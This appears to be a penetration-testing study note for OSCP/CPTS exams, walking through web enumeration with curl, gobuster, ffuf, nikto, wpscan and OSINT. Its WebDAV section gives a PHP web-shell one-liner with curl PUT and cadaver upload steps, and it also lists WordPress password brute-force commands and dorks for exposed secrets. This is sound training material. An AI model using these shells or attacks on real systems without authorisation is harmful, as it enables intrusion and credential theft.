# 03b — Web Enumeration

Run whenever **80, 443, 8080, 8443** (or any port Nmap calls `http`/`ssl/http`) is open. Web is the most common way in on both exams, so be thorough. The order: **manual checks → vhosts → directory brute force → vulnerability sweep → CMS tools**, then go through everything you found by hand. Don't skip straight to Gobuster.

Flag references → [[gobuster]] · [[ffuf]] · [[curl]]. Per-port enumeration of everything else → [[enumeration]].

## Contents

- [[#Step 1 — Manual Checks (do these first)|Step 1 — Manual Checks]]
- [[#Step 2 — Vhosts and Subdomains|Step 2 — Vhosts and Subdomains]]
- [[#Step 3 — Directory and File Brute Force|Step 3 — Directory and File Brute Force]]
- [[#Step 4 — Vulnerability Sweep|Step 4 — Vulnerability Sweep]]
- [[#Step 5 — CMS-Specific Enumeration|Step 5 — CMS-Specific Enumeration]]
- [[#WebDAV (HTTP PUT enabled)|WebDAV]]
- [[#OSINT — Real / External Targets Only|OSINT]]
- [[#What to Look For|What to Look For]]
- [[#Exam Workflow|Exam Workflow]]
- [[#Summary|Summary]]
- [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

> **Wordlists:** Kali installs SecLists at `/usr/share/seclists/` (`sudo apt install seclists`). Pwnbox and some images use `/usr/share/wordlists/seclists/`. Check with `ls` and adjust.

> **OSCP rules for web tools:** gobuster, ffuf, feroxbuster, whatweb, wpscan and manual testing are fine. **sqlmap** and other automated exploitation tools are **banned**, and so are mass vulnerability scanners like Nessus and OpenVAS. Metasploit modules (including WMAP and auxiliary scanners) count toward the **one-machine** limit. Nikto isn't named in the guide, but check the current exam guide. **CPTS:** no tool restrictions.

---

## Step 1 — Manual Checks (do these first)

Fast, almost no noise, and they often give you the answer straight away.

### robots.txt

Tells search engines which paths **not** to index. Sites often list their most sensitive paths here to hide them, which makes it a goldmine.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
curl -s http://<target>/robots.txt
```

Every `Disallow:` entry is worth opening by hand: admin panels, login pages, backup folders, API paths.

### sitemap.xml

Lists every page the site **wants** indexed: a free map of the application.

```bash
curl -s http://<target>/sitemap.xml
```

### HTTP Response Headers

Headers leak server software, framework, language and versions: all useful for finding CVEs.

```bash
curl -I http://<target>                          # response headers only
curl -sIL http://<target>                        # follow every redirect, headers of EACH hop (http → https → www …)
curl -v http://<target> 2>&1 | grep -i "< "      # headers of a normal GET (some servers answer HEAD differently)
```

|Header|Tells you|
|---|---|
|`Server: Apache/2.4.49`|Server + version → `searchsploit apache 2.4.49`|
|`X-Powered-By: PHP/7.2.0` / `ASP.NET`|Language + version → pick `-x` extensions in Step 3|
|`Set-Cookie: PHPSESSID=…` / `JSESSIONID` / `ASP.NET_SessionId`|Backend language (PHP / Java / .NET)|
|`X-Generator: WordPress 5.8` / `X-Drupal-Cache`|CMS → Step 5|
|`X-Redirect-By: WordPress` · `Link: <…/wp-json/>`|WordPress, even when the page doesn't say so. `/wp-json/wp/v2/users` often lists usernames|
|`Location:` on a redirect to a **hostname**|The domain name → `/etc/hosts` + vhost fuzzing (Step 2)|

> **Redirects hide headers.** A `301`/`302` answer often comes from a different layer than the final page (Apache first, then WordPress). Check the headers of every hop (`-L`), not just the first.

### HTTP Methods (WebDAV check)

Always check which methods the server allows. `PUT` means you may be able to upload files directly.

```bash
curl -i -X OPTIONS http://<target>               # allowed methods in the Allow: header
nmap --script http-methods -p 80 <target>
#   PUT / DELETE / MKCOL present → WebDAV likely → WebDAV section below
```

### Technology Detection

```bash
whatweb http://<target>                          # CMS, frameworks, server software
whatweb -v http://<target>                       # verbose: every plugin's finding
```

Browser alternative: the **Wappalyzer** extension shows the stack of every page you visit.

### Page Source

Read the page in a browser, **and read its source** (`Ctrl+U`, or `curl -s http://<target> | less`):

- HTML comments (`<!-- TODO: remove test account … -->`), hidden form fields, usernames, email addresses.
- Linked `.js` files: API endpoints, hardcoded keys, internal hostnames.
- Version strings in footers, generator meta tags, and `/readme.html`, `/CHANGELOG.txt`, `/license.txt`.
- Login pages: try **default credentials** for that product (`admin:admin`, the vendor's documented default).

**CMS + version in one line:** many CMSs add a `<meta name="generator">` tag naming the software that built the page:

```bash
curl -s http://<target>/ | grep -i '<meta name="generator"'
#   <meta name="generator" content="WordPress 6.4.2" />     ← CMS + exact version → Step 5 + searchsploit
#   <meta name="generator" content="Joomla! - Open Source Content Management" />
```

> No output? Not every CMS adds it, and admins sometimes remove it. Check other pages too (`/index.php`, the login page), then use whatweb and the version files above.

### TLS Certificate (HTTPS)

The certificate can name more hostnames (vhosts):

```bash
openssl s_client -connect <target>:443 </dev/null 2>/dev/null | openssl x509 -noout -subject -ext subjectAltName
```

### Favicon Fingerprinting

A framework's default favicon identifies it if nobody replaced it.

```bash
curl -s http://<target>/favicon.ico | md5sum
```

Look the hash up in the [OWASP favicon database](https://wiki.owasp.org/index.php/OWASP_favicon_database). That needs internet, so it's mostly for real tests.

### WAF Check

A web application firewall (WAF) in front of the site blocks or rate-limits suspicious requests, which can make brute forcing return nothing.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo apt install wafw00f                       # Kali. Pwnbox / other: pip3 install wafw00f
wafw00f http://<target>                        # stops at the first WAF it recognises
wafw00f -a https://<target>                    # -a = test for ALL WAFs (there can be more than one)
wafw00f -v http://<target>                     # verbose: shows the requests it sends
wafw00f -i urls.txt -o waf.txt                 # many sites/vhosts from a file, save results
wafw00f -l                                     # list every WAF it can detect
```

|Output|Means|Do|
|---|---|---|
|`is behind Wordfence (Defiant) WAF`|WAF identified (here: a WordPress plugin)|Slow down (`-t 10`), expect 403s and blocks. Note it for the report|
|`seems to be behind a WAF or some sort of security solution`|Something filters requests, but it's unknown|Same|
|`No WAF detected by the generic detection`|Probably no WAF|Scan normally|

> Rare in exam labs, common on real tests. If a scan suddenly returns only 403s or timeouts, rerun `wafw00f` and check whether **you** got blocked.

---

## Step 2 — Vhosts and Subdomains

Found a domain name (redirect, certificate, page content, DNS)? Add it to `/etc/hosts`, browse by name, and look for more sites on the same server.

> [!IMPORTANT]
> **Once a subdomain is found, repeat the loop:**
> 1. Add it to `/etc/hosts`
> 2. Enumerate **that** subdomain too (vhosts, dirs, crawl)
> 3. Keep going until there are **no more results**
>
> ```
> inlanefreight.htb ──► web1337.inlanefreight.htb ──► dev.web1337.inlanefreight.htb ──► …

```

### Subdomain Enumeration (DNS)

Only works when there's a **DNS server** to ask.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
gobuster dns -d inlanefreight.htb \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -i -r <dns-server>
#   -i = show IPs · -r = ask THIS DNS server (lab: the target with 53 open; your own resolver doesn't know .htb)
```

> **DNS brute force vs vhost fuzzing:** `gobuster dns` asks a **DNS server**, so it only finds names with DNS records. Vhost fuzzing (below) asks the **web server** and finds sites with no DNS record at all. Full DNS workflow (AXFR first, dnsenum) → [[enumeration]] DNS.

### Virtual Host Enumeration (vhost fuzzing)

One web server (one IP) often hosts **several websites**. The browser sends the site name in the HTTP **`Host:` header**, and the server uses it to pick which site to return. Same IP, different `Host:` = possibly a completely different app (`forum.`, `dev.`, `admin.`).

**Vhost fuzzing** = send many requests to the same IP, each with a different `Host:` name, and see which ones return something different from the default page. It finds sites that have **no DNS record at all**, which DNS brute force can't.

|Hosting type|How sites are separated|How you find them|
|---|---|---|
|**Name-based** (most common)|`Host:` header, same IP and port|**Vhost fuzzing** (below)|
|Port-based|Different ports (`:80`, `:81`, `:8080`)|Full port scan `-p-` → [[nmap]]|
|IP-based|Different IPs|Host discovery / scanning each IP|

#### Step 1 — Get the domain, and add it to `/etc/hosts`

The domain comes from DNS, the site's links/redirects, the TLS certificate, or the box description.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
echo "<target_IP>  inlanefreight.htb" | sudo tee -a /etc/hosts
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" http://inlanefreight.htb       # baseline: code + size
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" -H "Host: nonexist123.inlanefreight.htb" http://<target_IP>   # what a "wrong" name returns
```

The second size is the **"not found" size**. Every fake name returns it, so filter it out in Step 2.

> **HTTPS bonus:** the certificate often lists other vhosts in its SAN field: `openssl s_client -connect <target_IP>:443 </dev/null 2>/dev/null | openssl x509 -noout -ext subjectAltName`

#### Step 2 — Fuzz

**Copy-ready: HTB lab** (you get an IP **and a port**, e.g. `154.57.164.76:33269`). In HTB walkthroughs, `STMPO` / `PORT` stands for that port:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 1. Name → IP in /etc/hosts (IP only, NO port in this file)
echo "154.57.164.76  inlanefreight.htb" | sudo tee -a /etc/hosts

# 2a. gobuster — domain + port in -u, full wordlist
gobuster vhost -u http://inlanefreight.htb:33269 \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  -t 60 --append-domain
#   Found: forum.inlanefreight.htb:33269 Status: 200 [Size: 100]

# 2b. ffuf — same result, faster, auto-filters the default page
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt:FUZZ \
     -u http://154.57.164.76:33269 -H "Host: FUZZ.inlanefreight.htb" -ac

# 3. Hits → /etc/hosts (same IP), then browse WITH the port
echo "154.57.164.76  forum.inlanefreight.htb" | sudo tee -a /etc/hosts
curl http://forum.inlanefreight.htb:33269/
```

> **Only want names starting with "vm"/"br"?** Filter the wordlist first: `grep -iE '^(vm|br)' <wordlist> > small.txt`, then use `-w small.txt`.

**General form** (any target):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# ffuf — FUZZ is replaced by each word
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ \
     -u http://<target_IP> -H "Host: FUZZ.inlanefreight.htb" -fs <not_found_size>
#   -fs = hide responses of this size · -ac = auto-calibrate (ffuf works out the filter itself)

# gobuster — -u must be the DOMAIN (from /etc/hosts), not the IP
gobuster vhost -u http://inlanefreight.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
     --append-domain -t 50 --exclude-length <not_found_size>
#   Found: forum.inlanefreight.htb Status: 200 [Size: 100]      ← hit
```

|gobuster option|Means|
|---|---|
|`--append-domain`|Builds `<word>.inlanefreight.htb` from the domain in `-u`. **Required in newer gobuster.** Without it, it tries just `forum`|
|`-t 50`|Threads (default 10)|
|`-k`|Ignore TLS certificate errors (`https://` targets)|
|`--exclude-length <size>`|Hide the "not found" size|
|`-o <file>`|Save results|

> **Use the domain in `-u`, not the IP,** with `--append-domain`. gobuster appends whatever host is in the URL, so `-u http://10.129.x.x` would try `forum.10.129.x.x`. (ffuf doesn't have this problem: you write the full `Host:` yourself.)

> **Non-standard port?** Put it in the URL: `-u http://inlanefreight.htb:81`. Each web port can have its own vhosts, so fuzz **every** web port you found.

> **Every word is a "hit"?** You didn't filter the default page. Find its size (Step 1) and use `-fs` / `--exclude-length`, or ffuf's `-ac`. Hits with a **different size or status** (200 vs 302 vs 401) are the real ones.

#### Step 3 — Use the hits

```bash
echo "<target_IP>  forum.inlanefreight.htb dev.inlanefreight.htb" | sudo tee -a /etc/hosts   # add to the existing line or a new one
```

Browse each one, then run the full web workflow (dir brute force, tech fingerprint) **per vhost**: the rest of this note. A dev or admin vhost is often the weak one.

> **Wordlist:** start with `subdomains-top1million-5000.txt`, then 20000, then **110000** when you find nothing new. HTB's module labs hide their answers in the **110000** list, so the 5000 list misses them. Vhost fuzzing is loud (thousands of requests) but allowed on OSCP and CPTS: gobuster and ffuf are not restricted tools.

---

## Step 3 — Directory and File Brute Force

Request thousands of likely paths and keep the ones that exist. Crawl the site too (below): together they cover linked **and** unlinked content. **Always add extensions (`-x`)**: without them you only find directories, not files like `config.php.bak`.

**Pick the wordlist** (`/usr/share/seclists/Discovery/Web-Content/`):

|Wordlist|Words|When|
|---|---|---|
|`common.txt`|~4,700|**First run**: quick|
|`raft-medium-directories.txt`|~30,000|Second run, deeper (folders)|
|`raft-medium-files.txt`|~17,000|Files **with** extensions already in the names (`config.php`, `web.config`…)|
|`directory-list-2.3-medium.txt`|~220,000|Nothing found yet. Slow|

### Crawling — map what the site links to

Brute force finds paths that **aren't** linked. A **crawler** (spider) does the opposite: it follows every link on the site and collects pages, files, emails, comments and JS files. Run both.

**ReconSpider** (HTB's Scrapy-based crawler, used in the module):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
pip3 install scrapy                       # Kali: add --break-system-packages, or use pipx/venv
wget -O ReconSpider.zip https://cdn.services-k8s.prod.aws.htb.systems/content/modules/144/ReconSpider.v1.2.zip
unzip ReconSpider.zip
python3 ReconSpider.py http://inlanefreight.com       # writes results.json in the current folder
#   use the hostname (add it to /etc/hosts first), not the IP, so vhost-based sites crawl correctly
```

> **Download it before the exam** and keep it in `~/tools`, so you don't depend on internet access. Pwnbox: copy it to your own machine, since Pwnbox files are lost after the session.

**Read `results.json` with jq**, one key at a time:

```bash
jq -r '.emails[]' results.json            # → users.txt (username format: first.last)
jq -r '.comments[]' results.json          # → hints, old paths, credentials left by developers
jq -r '.external_files[]' results.json    # → download PDFs/docs, check metadata: exiftool <file> (author = username)
jq -r '.js_files[]' results.json          # → read for API endpoints, keys, hidden paths
jq -r '.links[]' results.json | grep -i inlanefreight | sort -u   # internal links only
jq -r '.form_fields[]' results.json       # → login / upload / search forms to test
```

|Key|What to do with it|
|---|---|
|`emails`|Usernames + format → [[credentials]]|
|`comments`|Read every one: developers leave notes, paths and passwords in HTML comments|
|`external_files`|Download and read. Document metadata often names the author (= a username)|
|`js_files`|Grep for `api`, `key`, `token`, `password`, `/admin`|
|`links`|New pages and subdomains (→ `/etc/hosts`, vhosts)|
|`form_fields`|Inputs to test (login, upload, search → injection)|

**Other crawlers:**

- **Burp Suite:** Community builds a **site map** automatically as you browse through its proxy (Target → Site map). The automatic crawler is Pro only.
- **OWASP ZAP:** free. Its **Spider** crawls automatically (Tools → Spider, or right-click the site → Attack → Spider).

> **OSCP:** crawling and spidering are fine. Don't use automatic **vulnerability scanning** features (Burp Pro's scanner, ZAP's Active Scan): the exam guide bans those. **CPTS:** no restriction.

### Commands per stack

Pick extensions from the stack you found in Step 1 (headers / whatweb).

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 3.1 Unknown stack
gobuster dir -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak,zip,conf,config,old,sql,env,log \
  -t 50 -o gob_root.txt

# 3.2 Linux / Apache / PHP
gobuster dir -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak,zip,conf,log,sql,env,old \
  -t 50 -o gob_root.txt

# 3.3 Windows / IIS
gobuster dir -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x asp,aspx,html,txt,bak,zip,config,old \
  -t 50 -o gob_root.txt

# 3.4 Java / Tomcat
gobuster dir -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x jsp,jspx,html,txt,bak,zip,xml,war \
  -t 50 -o gob_root.txt

# 3.5 Maximum / stuck — "everything" (small wordlist only, see box below)
gobuster dir -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,asp,aspx,jsp,html,htm,txt,bak,old,zip,tar,gz,sql,conf,config,env,log,xml,json,ini,cfg,sh,py,rb \
  -t 50 -o gob_all.txt
```

> **How big can a scan get?** Requests = **words × (extensions + 1)**. `common.txt` with ~24 extensions ≈ 120,000 requests: a few minutes, fine. `directory-list-2.3-medium` with the same extensions ≈ 5 million: hours, don't. **Wide list → few extensions, small list → many extensions.**

### Going deeper

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Big list WITHOUT extensions → finds folders fast
gobuster dir -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 50 -o gob_dirs.txt

# File wordlist instead of many extensions
gobuster dir -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -t 50 -o gob_files.txt

# Found a folder? Brute-force INSIDE it (with extensions)
gobuster dir -u http://<target>/admin/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,bak -t 50

# feroxbuster — recursive: goes into every folder it finds automatically (good for nested / JS-heavy apps)
feroxbuster -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,bak

# ffuf — same job, faster on big runs, flexible filters
ffuf -u http://<target>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.txt,.bak -fc 404
```

> **Multi-line commands need `\` at the end of each line**, otherwise the shell runs the first line alone. **Vhosts:** use the **hostname** in `-u` (`http://dev.inlanefreight.htb`), not the IP, or you scan the default site again. **Speed:** `-t 50` is a good default. Higher over the VPN mostly causes timeouts and missed results.

### Reading the results

|Status|Means|Do|
|---|---|---|
|`200`|Exists, readable|Open it|
|`301` / `302`|Redirect (often a folder → `folder/`, or to a login page)|Follow it. Brute-force inside folders|
|`401`|Needs HTTP authentication|Default creds, or brute force once you have usernames|
|`403`|**Exists**, but forbidden|Brute-force **inside** it (files can be readable even when the folder isn't), try other methods|
|`500`|Server error|Often a script that needs parameters → interesting|

> **Error: "the server returns a status code that matches the provided options for non existing urls"** = every path returns the same answer (a wildcard / catch-all). Find the size of that fake answer and exclude it: `--exclude-length <size>` (gobuster), `-fs <size>` (ffuf).

---

## Step 4 — Vulnerability Sweep

**Nikto** checks for known vulnerable versions, default files, dangerous methods and misconfigurations. It's noisy, so run it in the background while you work by hand, and **confirm everything it reports**. Every CVE it names → `searchsploit`.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nikto -h http://<target> -o nikto.txt
nikto -h http://<target> -o nikto.html -Format html     # HTML report (evidence)
nikto -h https://<target> -ssl
nikto -h http://<target> -Tuning b                      # software identification only: faster, quieter
```

Nikto output is mostly **missing security headers** (HSTS, X-Content-Type-Options…): report material, rarely a way in. What you want from it: versions (`appears to be outdated`), default files (`license.txt`, `readme`), login pages and admin paths. `returns a valid response with junk HTTP methods` = expect false positives.

**Nmap's web scripts** are a quieter alternative:

```bash
sudo nmap -p 80 --script http-enum,http-methods,http-headers <target>   # common paths, methods, headers
```

**WMAP (Metasploit plugin):** runs web scans inside msfconsole and stores findings in its database. Useful when you're already working in msfconsole.

```bash
# ── msfconsole ────────────────────────────────────────────────
load wmap                        # load the plugin
wmap_sites -a http://<target>    # add a site
wmap_sites -l                    # list added sites
wmap_targets -t http://<target>  # set it as the target
wmap_targets -l                  # confirm the target
wmap_run -t                      # list modules that WILL run (dry run)
wmap_run -e                      # execute the scan
wmap_vulns -l                    # findings
vulns                            # also stored in the main database
```

> ⚠️ **OSCP:** WMAP runs Metasploit modules, so it uses your **one** Metasploit machine. Prefer gobuster + nikto + manual checks. **CPTS:** fine.

---

## Step 5 — CMS-Specific Enumeration

When whatweb, headers or the page source show a CMS, switch to its own tool. It's far more effective than generic brute forcing.

### WordPress — WPScan

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Basic scan
wpscan --url http://<target>

# Full enumeration, including aggressive plugin detection
wpscan --url http://<target> --enumerate u,ap,at,cb,dbe --plugins-detection aggressive -o wpscan.txt

# Users + all plugins + all themes
wpscan --url http://<target> --enumerate u,ap,at

# Vulnerable plugins/themes — needs a free API token from wpscan.com AND internet
wpscan --url http://<target> --enumerate u,vp,vt --api-token <TOKEN>
```

|Code|Enumerates|
|---|---|
|`u`|Users|
|`ap` / `at`|**All** plugins / themes|
|`vp` / `vt`|**Vulnerable** plugins / themes (API token + internet)|
|`cb`|Config backups (`wp-config.php.bak`…)|
|`dbe`|Database exports|
|`tt`|Timthumbs|

> **In the exam there's no internet**, so `vp`/`vt` find nothing. Use `ap,at`, note every plugin and theme **version**, then `searchsploit <plugin> <version>`.

**Password attacks:**

```bash
# One user
wpscan --url http://<target> --usernames admin --passwords /usr/share/wordlists/rockyou.txt

# Several users: comma-separated or a file (one per line)
wpscan --url http://<target> --usernames c0ldd,hugo,philip --passwords /usr/share/wordlists/rockyou.txt
wpscan --url http://<target> --usernames users.txt --passwords /usr/share/wordlists/rockyou.txt

# Pick the method
wpscan --url http://<target> --usernames users.txt --passwords /usr/share/wordlists/rockyou.txt --password-attack xmlrpc
#   xmlrpc   = one small API call per guess to /xmlrpc.php → much faster (default if XML-RPC is enabled)
wpscan --url http://<target> --usernames users.txt --passwords /usr/share/wordlists/rockyou.txt --password-attack wp-login
#   wp-login = the normal login form → slower, but works when XML-RPC is disabled
```

|Extra option|Use|
|---|---|
|`-t 50`|Threads (default 5)|
|`--random-user-agent`|Avoid a blocked default user agent|
|`--disable-tls-checks`|Self-signed HTTPS|
|`-o scan.txt`|Save output|

> **WordPress chain:** users (`--enumerate u`, or `/?author=1`, `/wp-json/wp/v2/users`) → password attack → admin panel → **Appearance → Theme File Editor** → put a PHP shell into a theme file (e.g. `404.php`) → RCE → [[shells]]. Or: a plugin version with a public exploit.

### Other CMSs

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Joomla
joomscan --url http://<target>
droopescan scan joomla -u http://<target>

# Drupal
droopescan scan drupal -u http://<target>

# Unknown CMS: detect + basic enumeration
cmseek -u http://<target>
```

> Whatever the CMS: find its **exact version** (page source, `/CHANGELOG.txt`, `/readme.html`, `/administrator/manifests/files/joomla.xml`) → `searchsploit <cms> <version>`.

---

## WebDAV (HTTP PUT enabled)

WebDAV is an HTTP extension that lets clients upload and manage files over the web. With weak permissions you can **upload a web shell** and get code execution. You'll spot it when `OPTIONS` / `http-methods` shows `PUT`, `DELETE`, `MKCOL` or `PROPFIND`, often on a `/webdav/` folder.

#### Step 1 — Detect

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nmap --script http-methods -p 80 <target>
curl -i -X OPTIONS http://<target>/            # Allow: … PUT, DELETE, MKCOL …
curl -i -X OPTIONS http://<target>/webdav/     # check specific folders too
```

#### Step 2 — davtest: what can you upload, and what executes?

`davtest` uploads test files of many types and reports which uploaded **and** which actually run. That tells you which kind of shell to plant.

```bash
davtest -url http://<target>/webdav
davtest -url http://<target>/webdav -auth user:pass     # if it needs creds
#   PUT  … SUCCEED   → this file type can be uploaded
#   EXEC … SUCCEED   → this type RUNS when requested (the one you want, e.g. "EXEC .php SUCCEED")
```

#### Step 3 — Upload the shell, trigger it

**With curl** (no extra tool):

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
curl -X PUT http://<target>/webdav/shell.php --data-binary @shell.php
curl -X PUT --user user:pass http://<target>/webdav/shell.php --data-binary @shell.php   # with WebDAV creds
curl "http://<target>/webdav/shell.php?cmd=whoami"
```

**With cadaver** (interactive WebDAV client, like an FTP client):

```bash
cadaver http://<target>/webdav
#   (log in if prompted)
#   dav:/> put shell.php        # upload
#   dav:/> ls                   # confirm it's there
#   dav:/> exit
curl "http://<target>/webdav/shell.php?cmd=id"
```

> **Extension blocked?** Use the alternatives davtest reports as executable: `.php` → `.phtml`, `.php5`; `.asp` → `.aspx`, `.asa`, `.cer`. Or upload as `.txt` and rename with `MOVE` (cadaver: `move shell.txt shell.asp`). Then upgrade to a reverse shell → [[shells]].

#### Needs credentials?

Try defaults and found creds first. Then:

```bash
hydra -L users.txt -P passwords.txt <target> http-get /webdav/     # no Metasploit → fine on OSCP

# Metasploit (⚠️ OSCP: counts toward the one-machine limit)
use auxiliary/scanner/http/webdav_scanner      # confirm WebDAV is enabled
use auxiliary/scanner/http/http_login          # brute-force HTTP basic auth
```

> **The chain:** detect PUT → `davtest` finds an executable type → upload a matching shell (curl PUT or cadaver) → browse to it for RCE → reverse shell → [[shells]]. More on credentials → [[credentials]].

---

## OSINT — Real / External Targets Only

Finds what the target has already made public, without touching it.

> **Exam relevance:** exam labs have **no internet** and aren't indexed, so none of this works there. It's for HTB modules, real external tests and understanding the methodology. Passive recon basics → [[02-RECON/index|02-RECON]].

### Google Dorking

|Dork|What it finds|
|---|---|
|`site:example.com`|All indexed pages|
|`site:example.com filetype:pdf`|Exposed documents (metadata → usernames)|
|`site:example.com inurl:admin`|Admin paths|
|`site:example.com intitle:"index of"`|Directory listings|
|`site:example.com ext:php inurl:?`|PHP pages with parameters (SQLi candidates)|
|`"example.com" filetype:sql`|Database dumps|
|`"example.com" filetype:env`|Exposed `.env` files|

### Wayback Machine

Old snapshots can show removed pages, old login pages or a previous tech stack that may still respond on the live server.

```
https://web.archive.org/web/*/example.com
```

### GitHub / Source Code

Developers accidentally commit credentials, API keys and config files to public repos. Search GitHub for:

```
org:targetcompany
"example.com" password
"example.com" api_key
.env example.com
```

Tools for automated secret scanning: **trufflehog**, **GitDorker**.

### S3 Buckets

Misconfigured buckets named after the company are often publicly readable.

```bash
curl -I https://<company>.s3.amazonaws.com
curl -I https://<company>-backup.s3.amazonaws.com
#   200 = public · 403 = exists but private · 404 = doesn't exist
```

---

## What to Look For

|Finding|Why it matters|
|---|---|
|Login pages (`/admin`, `/wp-admin`, `/manager/html`)|Default creds, password attacks, SQL injection|
|File upload forms|Web shell upload|
|WebDAV / PUT enabled|Direct web shell upload → RCE|
|`robots.txt` / `sitemap.xml`|Hidden paths / full site map|
|`.env`, `config.php`, `web.config`, `wp-config.php.bak`|Database and API credentials|
|`backup.zip`, `db.sql`, `*.bak`, `*.old`, `.git/`|Source code or full database (`.git/` → dump with `git-dumper`)|
|`development.log`, `error.log`, stack traces|Internal paths, credentials, versions|
|`/phpmyadmin`, `/adminer.php`|Direct database access with found/default creds|
|CMS detected (WordPress / Joomla / Drupal)|CMS tool (Step 5) + exact version → searchsploit|
|API endpoints (`/api/v1/`, `/graphql`, `/swagger`)|Often lack authentication|
|`403` on a folder|It exists: brute-force inside it|
|Default pages (Apache / IIS / Tomcat)|Confirms the stack. Tomcat → `/manager/html` with default creds|

---

## Exam Workflow

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 1. Manual first — free and fast
curl -sIL http://<target>
curl -s http://<target>/robots.txt
curl -s http://<target>/sitemap.xml
curl -i -X OPTIONS http://<target>                 # PUT? → WebDAV
whatweb -v http://<target>                         # + read the page and its source in a browser

# 2. Domain name found? → /etc/hosts → vhost fuzzing
echo "<target> inlanefreight.htb" | sudo tee -a /etc/hosts
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://<target> -H "Host: FUZZ.inlanefreight.htb" -ac

# 3. Background sweep
nikto -h http://<target> -o nikto.txt &

# 4. Directory + file brute force (per site / vhost, extensions from the stack)
gobuster dir -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,html,bak,zip -t 50 -o gob.txt

# 5. CMS detected? → its tool (wpscan --enumerate u,ap,at …).  PUT enabled? → davtest → upload shell

# 6. Open every 200 / 301 / 403 by hand · default creds on every login · download and read every file

# 7. Nothing yet? Go deeper
gobuster dir -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 50 -o gob_dirs.txt
gobuster dir -u http://<target>/admin/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,bak -t 50
#    + bigger vhost list (20000 / 110000), every other web port
```

---

## Summary

|Method|Tools|When|
|---|---|---|
|Manual|`curl`, `whatweb`, page source, `http-methods`, favicon, `wafw00f`|Always, first. Almost no noise|
|Vhosts / subdomains|`ffuf -H "Host: …"`, `gobuster vhost`, `gobuster dns`|Whenever you have a domain name|
|Directory brute force|`gobuster`, `feroxbuster`, `ffuf`|Every site and vhost|
|Crawling|ReconSpider, Burp site map, ZAP Spider|Every site and vhost: finds what's linked (emails, comments, files)|
|Vulnerability sweep|`nikto`, Nmap `http-*` scripts (WMAP: OSCP limit)|Background, while working by hand|
|CMS|`wpscan`, `joomscan`, `droopescan`, `cmseek`|When a CMS is detected|
|WebDAV|`davtest`, `cadaver`, `curl -X PUT`|When PUT is enabled|
|OSINT|Google dorks, Wayback, GitHub, S3|Real external targets only (no internet in exams)|

---

## Exam Tips (CPTS / OSCP)

- **Every web port, every vhost, separately.** `:8080` and `dev.<domain>` are different sites, each with its own Steps 1–5.
- **Manual beats tools.** Page source, comments, JS files and default creds solve more boxes than scanners.
- **Always use `-x` extensions** matched to the stack. Backups (`.bak`, `.old`, `.zip`) are classic finds.
- **Versions → searchsploit.** Every version from headers, whatweb, CMS files or nikto.
- **Save output (`-o`)**: gobuster/nikto results are report evidence → [[reporting]].
- **OSCP:** no sqlmap, no Metasploit WMAP/auxiliary unless it's your one Metasploit machine. **CPTS:** everything is allowed, but you still need to explain each step in the report.
- **Found credentials anywhere?** Try them on every login page and every other service → [[credentials]].